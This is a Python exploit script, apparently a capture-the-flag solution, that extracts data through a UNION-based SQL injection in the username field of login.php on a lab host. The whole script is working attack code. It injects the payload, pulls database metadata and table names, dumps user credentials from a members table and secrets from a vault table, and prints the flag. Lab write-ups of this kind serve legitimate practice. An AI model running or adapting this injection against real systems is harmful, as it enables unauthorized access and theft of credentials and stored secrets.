#!/usr/bin/env python3
"""Extracción de datos mediante SQL injection UNION-based en login.php."""
import html
import re
import sys

import requests

BASE = "http://172.17.0.2"


def sqli(expr: str) -> str:
    """Inyecta una expresión SQL de una columna y devuelve el valor mostrado como Clearance."""
    s = requests.Session()
    payload = f"' UNION SELECT 'x',({expr}) -- -"
    r = s.post(
        f"{BASE}/login.php",
        data={"username": payload, "password": "x"},
        allow_redirects=False,
        timeout=5,
    )
    if r.status_code != 302:
        return ""
    r = s.get(f"{BASE}/dashboard.php", timeout=5)
    m = re.search(r"Clearance:\s*([^<]*)</div>", r.text)
    return html.unescape(m.group(1)).strip() if m else ""


def rows(expr: str):
    raw = sqli(expr)
    return [row for row in raw.split(",") if row]


def main() -> int:
    print("[*] SQLi UNION-based -> http://172.17.0.2/login.php")
    print(f"[+] database() : {sqli('database()')}")
    print(f"[+] user()     : {sqli('user()')}")
    print(f"[+] version()  : {sqli('version()')}")

    tables = sqli(
        "select group_concat(table_name) from information_schema.tables "
        "where table_schema=database()"
    )
    print(f"[+] Tablas ({len(tables.split(','))}): {tables}")
    counts = []
    for table in ("departments", "employees", "projects"):
        counts.append(f"{table}={sqli(f'select count(*) from {table}')}")
    print("[+] Filas: " + ", ".join(counts))

    print("\n[+] members (5)")
    print("    id  usuario       password              clearance")
    for row in rows(
        "select group_concat(concat_ws(0x3a,id,username,password,clearance)) from members"
    ):
        rid, user, password, clearance = row.split(":")
        print(f"    {rid:<3} {user:<13} {password:<21} {clearance}")

    print("\n[+] vault (3)")
    vault_rows = rows(
        "select group_concat(concat_ws(0x3a,id,label,secret)) from vault"
    )
    flag = ""
    for row in vault_rows:
        rid, label, secret = row.split(":", 2)
        print(f"    {rid:<3} {label:<23} {secret}")
        if secret.startswith("ECLIPSE{"):
            flag = secret

    if flag:
        print(f"\n[!] FLAG: {flag}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
